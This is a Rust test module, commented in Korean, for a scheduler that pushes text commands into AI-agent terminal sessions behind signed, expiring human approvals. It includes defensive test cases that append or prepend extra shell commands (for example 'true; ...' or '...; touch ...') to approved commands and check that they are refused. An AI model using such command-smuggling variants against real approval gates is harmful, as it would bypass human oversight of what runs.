                            std::fs::write(cys.join(file), br#"{"records":[]}"#).expect("빈 records 저장소");
                        }
                    }
                    "main-only-trace-masked-by-ttl-id" => {
                        let secret = approval::signing_secret().expect("시험 루트 시크릿");
                        let cwd = std::env::current_dir().ok().map(|p| p.to_string_lossy().to_string());
                        let mut main = matching_record(&cmd, cwd.as_deref());
                        main.sign(&secret);
                        let mut ttl = matching_record("echo", cwd.as_deref());
                        ttl.id = main.id.clone();
                        ttl.expires_at = Some(4_102_444_800.0);
                        ttl.sign(&secret);
                        std::fs::write(
                            cys.join("approvals.json"),
                            serde_json::to_vec(&json!({"records": [main]})).expect("main 흔적 직렬화"),
                        )
                        .expect("main 흔적 직접 저장");
                        std::fs::write(
                            cys.join("approvals-ttl.json"),
                            serde_json::to_vec(&json!({"records": [ttl]})).expect("TTL 가림 직렬화"),
                        )
                        .expect("TTL 가림 직접 저장");
                        let records = approval::try_load_records().expect("같은 ID 승인 병합 성공 전제");
                        assert_eq!(records.len(), 1, "TTL 이 main 흔적을 가린 전제");
                        assert_eq!(records[0].command_prefix, ["echo"], "병합 뒤 무관한 TTL 접두만 남는다");
                    }
                    "broken-ttl" | "broken-main" => {
                        let file = if case == "broken-ttl" { "approvals-ttl.json" } else { "approvals.json" };
                        std::fs::write(cys.join(file), b"{broken-json").expect("깨진 승인 JSON");
                    }
                    "secret-directory" => {
                        std::fs::create_dir(cys.join(".approval-secret")).expect("시크릿 경로를 디렉터리로");
                    }
                    "expired" | "wrong-secret" => {
                        let secret = approval::signing_secret().expect("시험 루트 시크릿");
                        let cwd = std::env::current_dir().ok().map(|p| p.to_string_lossy().to_string());
                        let mut record = matching_record(&cmd, cwd.as_deref());
                        if case == "expired" {
                            record.expires_at = Some(1001.0);
                            record.sign(&secret);
                        } else {
                            let mut other_secret = secret.clone();
                            other_secret[0] ^= 0xff;
                            record.sign(&other_secret);
                        }
                        approval::save_records(&[record]).expect("시험 승인 저장");
                    }
                    "other-cwd" | "other-env" | "unnormalized-cwd" => {
                        let secret = approval::signing_secret().expect("시험 루트 시크릿");
                        let cwd = std::env::current_dir().ok().map(|p| p.to_string_lossy().to_string());
                        let mut record = matching_record(&cmd, cwd.as_deref());
                        match case {
                            "other-cwd" => record.cwd = approval::normalize_cwd(Some("/nonexistent-other-cwd")),
                            "other-env" => record.environment.push(("CYS_B_TEST_ENV".into(), "1".into())),
                            "unnormalized-cwd" => record.cwd = Some("/nonexistent-other-cwd/".into()),
                            _ => unreachable!(),
                        }
                        record.sign(&secret);
                        approval::save_records(&[record]).expect("시험 승인 저장");
                        let records = approval::try_load_records().expect("시험 승인 다시 읽기");
                        assert_eq!(records.len(), 1);
                        let record = &records[0];
                        assert!(!record.matches(&cmd, cwd.as_deref(), &[]), "{case}: 폴더·환경 불일치 전제");
                        assert!(record.has_valid_signature(&secret), "{case}: 유효 서명 전제");
                        assert!(!record.is_expired(now_epoch()), "{case}: 미만료 전제");
                    }
                    "unrelated-record" => {
                        let secret = approval::signing_secret().expect("시험 루트 시크릿");
                        let cwd = std::env::current_dir().ok().map(|p| p.to_string_lossy().to_string());
                        let mut record = matching_record("printf unrelated", cwd.as_deref());
                        record.sign(&secret);
                        assert!(!record.matches(&cmd, cwd.as_deref(), &[]), "무관한 명령 전제");
                        assert!(record.has_valid_signature(&secret), "유효 서명 전제");
                        assert!(!record.is_expired(now_epoch()), "미만료 전제");
                        approval::save_records(&[record]).expect("시험 승인 저장");
                    }
                    _ => unreachable!(),
                }
                let confirmed = retired_text_command_confirmed_unapproved(&cmd);
                assert_eq!(confirmed, matches!(case, "unapproved" | "unrelated-record" | "empty-records-both-files"), "{seed_id}/{case}");
                let denied = text_command_allowed(&cmd).is_err();
                assert!(!confirmed || denied, "{seed_id}/{case}: 건너뜀 관문과 실행 검사 불일치");
                assert!(denied, "{seed_id}/{case}: 기존 거부 유지");
            }
        }
    }

    // 조회 중 같은 뮤텍스를 다시 잡으므로 주입 때만 잠그고, 패닉 때도 그 문구를 거둔다.
    struct InjectedRetiredText(String);

    impl InjectedRetiredText {
        fn new(cmd: &str) -> Self {
            TEST_RETIRED_SEED_TEXT_COMMANDS
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .push(cmd.to_string());
            Self(cmd.to_string())
        }
    }

    impl Drop for InjectedRetiredText {
        fn drop(&mut self) {
            TEST_RETIRED_SEED_TEXT_COMMANDS
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .retain(|cmd| cmd != &self.0);
        }
    }

    #[tokio::test(flavor = "current_thread")]
    async fn approved_retired_text_runs_and_recovers_after_store_outage() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        for use_env in [false, true] {
            let root = TempRoot::new(if use_env { "approved-env" } else { "approved-file" });
            let _store = approval::tests::with_store_root(&root.0);
            let _env = WithoutSecretEnv::new();
            let secret = if use_env {
                let secret = b"retired-text-test-env-secret-only".to_vec();
                std::env::set_var("CYS_APPROVAL_SECRET_B64", approval::b64_encode(&secret));
                secret
            } else {
                approval::signing_secret().expect("시험 루트 시크릿")
            };
            let marker = root.0.join("ran");
            let quoted_marker = marker.to_string_lossy().replace('\'', "'\\''");
            let cmd = format!("touch '{quoted_marker}' && printf ok");
            let _retired = InjectedRetiredText::new(&cmd);
            assert!(is_retired_seed_text_command(&cmd));
            assert!(!is_trusted_builtin_text_command(&cmd));
            let cwd = std::env::current_dir().ok().map(|p| p.to_string_lossy().to_string());
            let mut record = matching_record(&cmd, cwd.as_deref());
            record.sign(&secret);
            approval::save_records(&[record]).expect("유효 승인 저장");
            assert!(text_command_allowed(&cmd).is_ok(), "실행 전 유효 승인");
            if use_env {
                assert!(!root.0.join(".cys/.approval-secret").exists(), "파일 키 없는 환경키 승인");
            }
            let daemon = test_daemon();
            let _daemon_dir = TempRoot(daemon.socket_path.parent().expect("임시 소켓 부모").to_path_buf());
            let id = unique("approved-retired");
            let _result = IsolatedResult::new(&id);
            let job = text_job(&id, &cmd, "push");
            let result_kind = || {
                job_result_ledger()
                    .lock()
                    .unwrap_or_else(|e| e.into_inner())
                    .get(&id)
                    .and_then(|entry| entry.last_result.map(JobResultKind::as_str))
                    .expect("발화 원장 결과")
            };
            fire(Arc::clone(&daemon), job.clone()).await;
            assert!(marker.exists(), "유효 승인 문구 실행: env={use_env}");
            assert_ne!(result_kind(), "skipped", "유효 승인을 건너뛰지 않는다");
            if !use_env {
                let ttl = root.0.join(".cys/approvals-ttl.json");
                std::fs::write(&ttl, b"{broken-json").expect("TTL 저장소 손상");
                std::fs::remove_file(&marker).expect("첫 실행 표지 제거");
                fire(Arc::clone(&daemon), job.clone()).await;
                assert_eq!(result_kind(), "error", "저장소 손상은 오류 유지");
                assert!(!marker.exists(), "저장소 손상 중에는 실행하지 않는다");
                std::fs::remove_file(&ttl).expect("손상된 TTL 파일 제거");
                fire(Arc::clone(&daemon), job).await;
                assert!(marker.exists(), "기존 승인으로 실행 복구");
                assert_ne!(result_kind(), "skipped", "복구한 승인을 건너뛰지 않는다");
            }
            drop(daemon);
        }
    }

    #[test]
    fn text_command_notes_classifies_raw_jobs() {
        let mut definitions = builtin_jobs().into_iter().filter(|job| job["text_command"].is_string());
        let mut mismatch = definitions.next().expect("문구 다른 내장 잡");
        let mismatch_id = mismatch["id"].as_str().unwrap().to_string();
        mismatch["text_command"] = json!("printf edited");
        let mut preempted = definitions.next().expect("선점 대조 잡");
        preempted.as_object_mut().unwrap().remove("_builtin");
        preempted["text_command"] = json!("printf edited");
        let mut old_version = definitions.next().expect("판 번호 대조 잡");
        old_version["_builtin_version"] = json!(BUILTIN_JOBS_VERSION + 1);
        old_version["text_command"] = json!("printf edited");
        let normal = definitions.next().expect("정상 내장 잡");
        let retired = json!({
            "id": "renamed-retired-note", "action": "push", "to": "master",
            "text_command": RETIRED_SEED_TEXT_COMMANDS[0].1
        });
        let jobs = vec![mismatch, retired, preempted, old_version, normal];
        assert_eq!(text_command_notes(&jobs), vec![
            (mismatch_id, "builtin-text-mismatch"),
            ("renamed-retired-note".to_string(), "retired-seed-text"),
        ]);
        let typed: Vec<Job> = serde_json::from_value(Value::Array(jobs)).expect("typed 잡 대조");
        let folded = serde_json::to_value(typed).expect("typed 잡 다시 직렬화");
        assert_eq!(text_command_notes(folded.as_array().expect("다시 접은 잡 배열")), vec![
            ("renamed-retired-note".to_string(), "retired-seed-text"),
        ]);
    }

    #[test]
    fn read_schedule_jobs_raw_is_none_on_missing_or_broken() {
        let root = TempRoot::new("raw-jobs");
        let path = root.0.join("schedule.json");
        assert!(read_schedule_jobs_raw(&path).is_none());
        assert!(!path.exists(), "없는 파일을 만들지 않는다");
        for body in ["{broken-json", "{\"jobs\":{}}"] {
            std::fs::write(&path, body).expect("읽기 실패 검체 저장");
            assert!(read_schedule_jobs_raw(&path).is_none());
            assert_eq!(std::fs::read_to_string(&path).unwrap(), body, "읽기 실패도 무접촉");
        }
        let jobs = vec![json!({"id": "raw", "_builtin": "learn", "_builtin_version": BUILTIN_JOBS_VERSION})];
        std::fs::write(&path, serde_json::to_vec(&json!({"jobs": jobs})).unwrap()).expect("정상 검체 저장");
        assert_eq!(read_schedule_jobs_raw(&path), Some(jobs));
    }

    #[test]
    fn text_command_notes_at_exposes_raw_notes_and_refreshes() {
        let root = TempRoot::new("status-notes");
        let path = root.0.join("schedule.json");
        assert_eq!(text_command_notes_at(&path), json!({}));
        std::fs::write(&path, b"{broken-json").expect("깨진 스케줄 검체");
        assert_eq!(text_command_notes_at(&path), json!({}));
        std::fs::write(&path, b"{\"jobs\":{}}").expect("비배열 스케줄 검체");
        assert_eq!(text_command_notes_at(&path), json!({}));
        let mut builtin = builtin_jobs()
            .into_iter()
            .find(|job| job["text_command"].is_string())
            .expect("text_command 내장 잡");
        let id = builtin["id"].as_str().unwrap().to_string();
        let original = builtin["text_command"].clone();
        builtin["text_command"] = json!("printf edited");
        std::fs::write(&path, serde_json::to_vec(&json!({"jobs": [builtin.clone()]})).unwrap()).expect("편집 검체 저장");
        let notes = text_command_notes_at(&path);
        assert_eq!(notes.as_object().expect("notes object").len(), 1);
        assert_eq!(notes[&id], "builtin-text-mismatch");
        builtin["text_command"] = original;
        std::fs::write(&path, serde_json::to_vec(&json!({"jobs": [builtin]})).unwrap()).expect("복원 검체 저장");
        assert_eq!(text_command_notes_at(&path), json!({}), "조회마다 편집을 다시 읽는다");
    }

    // 승인 없는 은퇴 문구 두 개 × push 계열 두 개 × 원래/변경 id는 skipped 한 건이며 실패가 아니다.
    #[tokio::test(flavor = "current_thread")]
    async fn retired_seed_text_without_approval_is_skipped_not_error() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let mut failures = Vec::new();
        for (seed_id, cmd) in retired_seed_texts() {
            for action in ["push", "push_queued"] {
                for id in [seed_id.as_str(), "my-renamed-job"] {
                    let root = TempRoot::new("unapproved");
                    let _store = approval::tests::with_store_root(&root.0);
                    let _env = WithoutSecretEnv::new();
                    let (result, events) = fire_observed(text_job(id, &cmd, action)).await;
                    let counts = event_counts(&events, id);
                    if result.last_result.map(JobResultKind::as_str) != Some("skipped")
                        || result.consecutive_failures != 0
                        || counts != [1, 0, 0]
                    {
                        failures.push(format!(
                            "seed={seed_id}, action={action}, id={id}: {result:?}, \
                             [skipped,error,fired]={counts:?}"
                        ));
                    }
                }
            }
        }
        // 의도된 빨강의 패닉이 공용 환경 락을 poison하지 않도록 관측 뒤 먼저 푼다.
        drop(_lock);
        assert!(failures.is_empty(), "{}", failures.join("\n"));
    }

    // 저장소/시크릿 판독 오류와 일치 레코드의 만료·서명 불일치는 건너뜀으로 숨기지 않고 error로 남긴다.
    #[tokio::test(flavor = "current_thread")]
    async fn retired_seed_text_with_unreadable_approval_state_keeps_error() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        for (seed_id, cmd) in retired_seed_texts() {
            for case in [
                "broken-ttl", "broken-main", "secret-directory", "expired", "wrong-secret",
                "other-cwd", "other-env", "unnormalized-cwd",
            ] {
                let root = TempRoot::new(case);
                let _store = approval::tests::with_store_root(&root.0);
                let _env = WithoutSecretEnv::new();
                let cys = root.0.join(".cys");
                std::fs::create_dir(&cys).expect("시험 승인 디렉터리");
                match case {
                    "broken-ttl" | "broken-main" => {
                        let file = if case == "broken-ttl" { "approvals-ttl.json" } else { "approvals.json" };
                        std::fs::write(cys.join(file), b"{broken-json").expect("깨진 승인 JSON");
                        assert!(approval::try_load_records().is_err(), "{case} 전제: 판독 실패");
                    }
                    "secret-directory" => {
                        std::fs::create_dir(cys.join(".approval-secret")).expect("시크릿 경로를 디렉터리로");
                        assert!(approval::signing_secret().is_none(), "시크릿 읽기 오류 전제");
                    }
                    "expired" | "wrong-secret" => {
                        let secret = approval::signing_secret().expect("시험 루트 시크릿");
                        let cwd = std::env::current_dir().ok().map(|p| p.to_string_lossy().to_string());
                        let mut record = matching_record(&cmd, cwd.as_deref());
                        let mut other_secret = secret.clone();
                        other_secret[0] ^= 0xff;
                        if case == "expired" {
                            record.expires_at = Some(1001.0);
                            record.sign(&secret);
                        } else {
                            record.sign(&other_secret);
                        }
                        approval::save_records(&[record]).expect("시험 승인 저장");
                        let records = approval::try_load_records().expect("시험 승인 다시 읽기");
                        assert_eq!(records.len(), 1);
                        let record = &records[0];
                        assert!(record.matches(&cmd, cwd.as_deref(), &[]), "{case}: 명령·cwd가 맞는 레코드");
                        assert_eq!(record.has_valid_signature(&secret), case == "expired", "{case}: 서명 전제");
                        assert_eq!(record.is_expired(now_epoch()), case == "expired", "{case}: 만료 전제");
                        if case == "wrong-secret" {
                            assert!(record.has_valid_signature(&other_secret), "다른 키로 서명한 레코드");
                        }
                    }
                    "other-cwd" | "other-env" | "unnormalized-cwd" => {
                        let secret = approval::signing_secret().expect("시험 루트 시크릿");
                        let cwd = std::env::current_dir().ok().map(|p| p.to_string_lossy().to_string());
                        let mut record = matching_record(&cmd, cwd.as_deref());
                        match case {
                            "other-cwd" => record.cwd = approval::normalize_cwd(Some("/nonexistent-other-cwd")),
                            "other-env" => record.environment.push(("CYS_B_TEST_ENV".into(), "1".into())),
                            "unnormalized-cwd" => record.cwd = Some("/nonexistent-other-cwd/".into()),
                            _ => unreachable!(),
                        }
                        record.sign(&secret);
                        approval::save_records(&[record]).expect("시험 승인 저장");
                        let records = approval::try_load_records().expect("시험 승인 다시 읽기");
                        assert_eq!(records.len(), 1);
                        let record = &records[0];
                        assert!(!record.matches(&cmd, cwd.as_deref(), &[]), "{case}: 폴더·환경 불일치 전제");
                        assert!(record.has_valid_signature(&secret), "{case}: 유효 서명 전제");
                        assert!(!record.is_expired(now_epoch()), "{case}: 미만료 전제");
                    }
                    _ => unreachable!(),
                }
                let id = unique(&format!("{seed_id}-{case}"));
                let (result, events) = fire_observed(text_job(&id, &cmd, "push")).await;
                assert_eq!(result.last_result.map(JobResultKind::as_str), Some("error"), "{id}: {result:?}");
                assert_eq!(result.consecutive_failures, 1, "{id}: {result:?}");
                assert_eq!(event_counts(&events, &id), [0, 1, 0], "{id}: {events:?}");
            }
        }
    }

    // 병합 결과가 가린 main 의 접두 흔적도 흔적이다(codex 구현 검증 F1).
    #[tokio::test(flavor = "current_thread")]
    async fn retired_seed_text_with_same_id_ttl_record_masking_main_trace_keeps_error() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let root = TempRoot::new("same-id-ttl-masking-main");
        let _store = approval::tests::with_store_root(&root.0);
        let _env = WithoutSecretEnv::new();
        let cys = root.0.join(".cys");
        std::fs::create_dir(&cys).expect("시험 승인 디렉터리");
        let secret = approval::signing_secret().expect("시험 루트 시크릿");
        let cwd = std::env::current_dir().expect("현재 폴더").to_string_lossy().to_string();
        let mut main = matching_record("python3", Some(&cwd));
        main.id = "same-id-x".to_string();
        main.sign(&secret);
        assert!(main.expires_at.is_none(), "main 무기한 전제");
        assert!(main.has_valid_signature(&secret), "main 유효 서명 전제");
        let mut ttl = matching_record("echo", Some(&cwd));
        ttl.id = "same-id-x".to_string();
        ttl.expires_at = Some(4_102_444_800.0);
        ttl.sign(&secret);
        assert!(!ttl.is_expired(now_epoch()), "TTL 미만료 전제");
        assert!(ttl.has_valid_signature(&secret), "TTL 유효 서명 전제");
        std::fs::write(
            cys.join("approvals.json"),
            serde_json::to_vec(&json!({"records": [main]})).expect("main 승인 직렬화"),
        )
        .expect("main 승인 직접 저장");
        std::fs::write(
            cys.join("approvals-ttl.json"),
            serde_json::to_vec(&json!({"records": [ttl]})).expect("TTL 승인 직렬화"),
        )
        .expect("TTL 승인 직접 저장");
        let records = approval::try_load_records().expect("같은 id 승인 병합 성공 전제");
        assert_eq!(records.len(), 1, "TTL이 main을 가린 전제");
        assert_eq!(records[0].command_prefix, ["echo"], "병합 뒤 TTL 접두만 남는다");
        let (seed_id, cmd) = retired_seed_texts()
            .into_iter()
            .find(|(id, _)| id == "content-channel-health-watch")
            .expect("python3 은퇴 시드 문구");
        let tokens = approval::tokenize(&cmd).expect("은퇴 시드 토큰화");
        assert_eq!(tokens.first().map(String::as_str), Some("python3"), "main 접두 흔적 전제");
        let id = unique(&format!("{seed_id}-same-id-ttl-masking-main"));
        let (result, events) = fire_observed(text_job(&id, &cmd, "push")).await;
        drop(_env);
        drop(_store);
        drop(root);
        drop(_lock);
        assert_eq!(result.last_result.map(JobResultKind::as_str), Some("error"), "{id}: {result:?}");
        assert_eq!(result.consecutive_failures, 1, "{id}: {result:?}");
        assert_eq!(event_counts(&events, &id), [0, 1, 0], "{id}: {events:?}");
    }

    // 은퇴 문구의 접두·접미·앞/뒤/이중 공백 변조는 계속 error이며 touch 표지가 생기지 않는다.
    #[tokio::test(flavor = "current_thread")]
    async fn retired_seed_text_tampered_variants_keep_error() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        for (seed_id, cmd) in retired_seed_texts() {
            let root = TempRoot::new("tampered");
            let _store = approval::tests::with_store_root(&root.0);
            let _env = WithoutSecretEnv::new();
            let marker = root.0.join("must-not-exist");
            let quoted_marker = marker.to_string_lossy().replace('\'', "'\\''");
            let variants = [
                ("prefix", format!("true; {cmd}")),
                ("suffix", format!("{cmd}; touch '{quoted_marker}'")),
                ("leading-space", format!(" {cmd}")),
                ("trailing-space", format!("{cmd} ")),
                ("double-space", cmd.replacen(' ', "  ", 1)),
            ];
            assert!(!marker.exists(), "표지 파일이 없는 초기 상태");
            for (variant, changed) in variants {
                assert_ne!(changed, cmd, "{seed_id}/{variant}: 실제 변조 전제");
                let id = unique(&format!("{seed_id}-{variant}"));
                let (result, events) = fire_observed(text_job(&id, &changed, "push")).await;
                assert_eq!(result.last_result.map(JobResultKind::as_str), Some("error"), "{id}: {result:?}");
                assert_eq!(result.consecutive_failures, 1, "{id}: {result:?}");
                assert_eq!(event_counts(&events, &id), [0, 1, 0], "{id}: {events:?}");
                assert!(!marker.exists(), "{id}: 거부한 명령의 touch가 실행됐다");
            }
        }
    }

    // to 없는 push는 기존 missing-to 오류를 먼저 내며 승인 시크릿을 만들지 않는다.
    #[tokio::test(flavor = "current_thread")]
    async fn retired_seed_text_job_missing_to_keeps_missing_to_error_and_creates_no_secret() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        for (seed_id, cmd) in retired_seed_texts() {
            let root = TempRoot::new("missing-to");
            let _store = approval::tests::with_store_root(&root.0);
            let _env = WithoutSecretEnv::new();
            let id = unique(&format!("{seed_id}-missing-to"));
            let mut job = text_job(&id, &cmd, "push");
            job.to = None;
            let (result, events) = fire_observed(job).await;
            assert_eq!(result.last_result.map(JobResultKind::as_str), Some("error"), "{id}: {result:?}");
            assert_eq!(result.consecutive_failures, 1, "{id}: {result:?}");
            assert!(result.last_detail.contains("push job missing 'to'"), "{id}: {result:?}");
            assert_eq!(event_counts(&events, &id), [0, 1, 0], "{id}: {events:?}");
            assert!(events.iter().any(|e| {
                e["name"] == "schedule.error"
                    && e["payload"]["job_id"].as_str() == Some(id.as_str())
                    && e["payload"]["error"].as_str().unwrap_or("").contains("push job missing 'to'")
            }), "{id}: {events:?}");
            assert!(!root.0.join(".cys/.approval-secret").exists(), "{id}: missing-to 전에 시크릿을 만들었다");
        }
    }

    // skipped·warning·error 스케줄 이벤트는 경보 라우팅으로 좌석에 재주입되지 않는다.
    #[test]
    fn schedule_skipped_and_warning_are_not_routable() {
        for name in ["schedule.skipped", "schedule.warning", "schedule.error"] {
            assert!(!crate::alert_route::routable(name), "{name}은 라우팅 대상이 아니다");
        }
    }

    // 현재 마커·버전을 유지한 내장 잡의 text_command 편집은 apply_builtin_jobs가 바이트 그대로 보존한다.
    #[test]
    fn builtin_job_with_edited_text_command_is_left_untouched() {
        let mut edited = builtin_jobs()
            .into_iter()
            .find(|job| job["text_command"].is_string())
            .expect("text_command가 있는 내장 잡");
        let id = edited["id"].as_str().expect("내장 잡 id").to_string();
        assert!(edited["_builtin"].is_string());
        assert_eq!(edited["_builtin_version"].as_u64(), Some(BUILTIN_JOBS_VERSION));
        edited["text_command"] = json!(format!("true; {}", edited["text_command"].as_str().unwrap()));
        let before = serde_json::to_vec(&edited).expect("편집한 내장 잡 바이트");
        let mut jobs = vec![edited];
        let _ = apply_builtin_jobs(&mut jobs);
        let matches: Vec<_> = jobs.iter().filter(|job| job["id"].as_str() == Some(id.as_str())).collect();
        assert_eq!(matches.len(), 1, "'{id}' 중복 생성 금지");
        assert_eq!(serde_json::to_vec(matches[0]).expect("반영 뒤 잡 바이트"), before, "'{id}' 편집 보존");
    }
}

/// ★(0.14.52 · S-a C6a) A schedule push settles on the writer's terminal (DESIGN-S-FROZEN-R3 §3.3 schedule row, §4.5): a refused
/// push writes and counts nothing and keeps its text in the seat queue; a written push counts its line submitted only after its
/// Return; input that arrives after the hand-off is never erased by the settlement. Real PTY seat (`sleep 30`) and writer
/// thread; the receiver proof is scripted through `Surface::receiver_proof`.
#[cfg(test)]
mod s_a_push_tests {
    use super::*;
    use crate::governance::{h_paint, InputOrigin, H_IDLE_SCREEN};
    use crate::receiver::ProofLoss;
    use serde_json::json;
    use std::sync::atomic::Ordering;

    fn rig(tag: &str) -> (Arc<Daemon>, Arc<crate::state::Surface>) {
        crate::delivery::tests::isolate_state_dir_for_thread(tag);
        crate::agent_write::set_test_sync_settle(true);
        let daemon = super::tests::test_daemon();
        let s = daemon
            .create_surface(None, Some("sleep 30".into()), None, Some("master".into()), 24, 80)
            .expect("seat");
        daemon.roles.lock().unwrap().insert("master".into(), s.id);
        daemon.surfaces.lock().unwrap().insert(s.id, s.clone());
        *s.agent_meta.lock().unwrap() = Some(("claude".into(), "/usr/local/bin/claude".into()));
        std::thread::sleep(Duration::from_millis(300));
        h_paint(&s, H_IDLE_SCREEN);
        (daemon, s)
    }

    fn job(id: &str) -> Job {
        serde_json::from_value(json!({"id": id, "every_minutes": 5, "action": "push", "to": "master", "text": "x"})).expect("job")
    }

    fn events(d: &Arc<Daemon>, name: &str) -> Vec<serde_json::Value> {
        d.bus.tail(5000).into_iter().filter(|e| e["name"] == name).collect()
    }

    fn counts(s: &Arc<crate::state::Surface>) -> (u64, u64) {
        (s.pending_input_bytes.load(Ordering::Relaxed), s.pending_input.lock().unwrap().human)
    }

    fn done(s: &Arc<crate::state::Surface>) {
        let _ = s.child.lock().unwrap().kill();
    }

    /// Refuses every admission: zero bytes.
    struct Refuse;
    impl crate::agent_write::Proof for Refuse {
        fn admit(&self) -> Result<(), ProofLoss> {
            Err(ProofLoss::Unknown("test_refuse".into()))
        }
        fn recheck(&self, _: crate::agent_write::Phase) -> Result<(), ProofLoss> {
            Ok(())
        }
    }

    /// Holds the admission until the specimen releases it (the writer thread waits; bounded 10 s).
    struct Gated(std::sync::Mutex<std::sync::mpsc::Receiver<()>>);
    impl crate::agent_write::Proof for Gated {
        fn admit(&self) -> Result<(), ProofLoss> {
            let _ = self.0.lock().unwrap().recv_timeout(Duration::from_secs(10));
            Ok(())
        }
        fn recheck(&self, _: crate::agent_write::Phase) -> Result<(), ProofLoss> {
            Ok(())
        }
    }

    /// Admits, then loses the proof right before the Return: the body is written, its Return is not (PartialExact).
    struct NoReturn;
    impl crate::agent_write::Proof for NoReturn {
        fn admit(&self) -> Result<(), ProofLoss> {
            Ok(())
        }
        fn recheck(&self, phase: crate::agent_write::Phase) -> Result<(), ProofLoss> {
            if phase == crate::agent_write::Phase::Submit {
                return Err(ProofLoss::Unknown("test_no_return".into()));
            }
            Ok(())
        }
    }

    fn verdict(h: Option<PushHandle>) -> Result<&'static str, String> {
        tokio::runtime::Builder::new_current_thread().enable_time().build().unwrap().block_on(push_verdict("pushed", h))
    }

    /// T-a1: zero bytes -> the ghost count stays, nothing is recorded as written, the text sits ONCE in the seat queue (per-job
    /// dedup on a second refusal), one refusal event per push, and the fire task reads `queued(refused)` (job result Queued).
    #[test]
    fn c6a_refused_push_writes_and_counts_nothing_and_keeps_the_text_in_the_queue() {
        let (d, s) = rig("c6a-refused");
        s.apply_pending_input(b"\x1b", InputOrigin::Human);
        let ghost = counts(&s);
        assert_ne!(ghost.0, 0, "premise: a ghost count");
        *s.receiver_proof.lock().unwrap() = Some(Arc::new(Refuse));
        let mut handed = None;
        let how = deliver_push_with(&d, &job("hb-r"), s.id, "[heartbeat] refused", None, &mut handed).expect("hand-off");
        assert_eq!(how, "pushed", "the hand-off label");
        assert_eq!(counts(&s), ghost, "a refused push changed the input count (counted at hand-off?)");
        assert!(s.inject_track.last_body().is_none(), "a body was recorded as written");
        let q: Vec<_> = s.pending_queue.lock().unwrap().iter().cloned().collect();
        assert_eq!(q.len(), 1, "the refused text was not kept in the seat queue: {q:?}");
        assert_eq!(q[0].from.as_deref(), Some("schedule:hb-r"));
        assert_eq!(q[0].text, "[heartbeat] refused");
        let refused = events(&d, "schedule.push_refused");
        assert_eq!(refused.len(), 1, "{refused:?}");
        assert_eq!(refused[0]["payload"]["diverted"], json!(true));
        assert!(events(&d, "schedule.push_cleared_pending").is_empty(), "a refused push announced a submitted line");
        let v = verdict(handed);
        assert_eq!(v, Ok("queued(refused)"));
        assert!(matches!(classify_fire_result(&v.map(|l| format!("{l} to master (surface:{})", s.id))), JobResultKind::Queued));
        // A second refusal of the same job: still one queued item (dedup), one more event.
        deliver_push_with(&d, &job("hb-r"), s.id, "[heartbeat] refused", None, &mut None).expect("hand-off 2");
        assert_eq!(s.pending_queue.lock().unwrap().len(), 1, "a second refusal queued the job twice");
        assert_eq!(events(&d, "schedule.push_refused").len(), 2);
        done(&s);
    }

    /// T-a2 (queue pair (b)): a healthy push writes body + Return once and only then counts the line submitted (ghost cleared).
    #[test]
    fn c6a_written_push_counts_the_line_submitted_after_its_return() {
        let (d, s) = rig("c6a-written");
        s.apply_pending_input(b"\x1b", InputOrigin::Human);
        let ghost = counts(&s);
        let mut handed = None;
        deliver_push_with(&d, &job("hb-w"), s.id, "[heartbeat] written", None, &mut handed).expect("hand-off");
        assert_eq!(counts(&s), (0, 0), "the written push did not count its line submitted");
        assert_eq!(s.inject_track.last_body().map(|b| b.norm.contains("written")), Some(true), "body not recorded as written");
        assert!(s.pending_queue.lock().unwrap().is_empty(), "a written push was also queued");
        let ev = events(&d, "schedule.push_cleared_pending");
        assert_eq!(ev.len(), 1, "{ev:?}");
        assert_eq!(ev[0]["payload"]["prev_bytes"], json!(ghost.0));
        assert_eq!(verdict(handed), Ok("pushed"));
        assert!(events(&d, "schedule.push_refused").is_empty());
        done(&s);
    }

    /// T-a4: a push stopped before its Return leaves its prefix in the composer: counted as machine input, never queued again,
    /// one partial event, and the fire task reports an error (not "pushed").
    #[test]
    fn c6a_push_stopped_before_its_return_counts_the_prefix_and_is_not_retyped() {
        let (d, s) = rig("c6a-partial");
        *s.receiver_proof.lock().unwrap() = Some(Arc::new(NoReturn));
        let mut handed = None;
        deliver_push_with(&d, &job("hb-p"), s.id, "[heartbeat] partial", None, &mut handed).expect("hand-off");
        assert!(counts(&s).0 > 0, "the written prefix was not counted as pending input");
        assert!(s.pending_queue.lock().unwrap().is_empty(), "a partial push was queued for a retype");
        let ev = events(&d, "schedule.push_partial");
        assert_eq!(ev.len(), 1, "{ev:?}");
        assert_eq!(ev[0]["payload"]["kind"], json!("partial_exact"));
        assert!(events(&d, "schedule.push_cleared_pending").is_empty());
        let v = verdict(handed);
        assert!(v.as_ref().is_err_and(|e| e.starts_with("push stopped part-way")), "{v:?}");
        done(&s);
    }

    /// T-a3: a human key that lands after the hand-off (while the writer still waits on admission) moves the input generation;
    /// the settlement then leaves that newer count alone instead of resetting it to 0.
    #[test]
    fn c6a_input_after_the_handoff_is_not_erased_by_the_settlement() {
        let (d, s) = rig("c6a-newer");
        let (tx, rx) = std::sync::mpsc::channel();
        *s.receiver_proof.lock().unwrap() = Some(Arc::new(Gated(std::sync::Mutex::new(rx))));
        crate::agent_write::set_test_sync_settle(false);
        let mut handed = None;
        deliver_push_with(&d, &job("hb-n"), s.id, "[heartbeat] newer", None, &mut handed).expect("hand-off");
        let h = handed.expect("handed");
        {
            let _g = s.input_gate.lock().unwrap();
            s.apply_pending_input(b"abc", InputOrigin::Human);
        }
        let newer = counts(&s);
        assert_ne!(newer.0, 0, "premise: a newer human count");
        tx.send(()).unwrap();
        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        while !h.request.is_settled() {
            assert!(std::time::Instant::now() < deadline, "push not settled in 10 s");
            std::thread::sleep(Duration::from_millis(5));
        }
        assert_eq!(counts(&s), newer, "the settlement erased input that arrived after the hand-off");
        assert!(events(&d, "schedule.push_cleared_pending").is_empty());
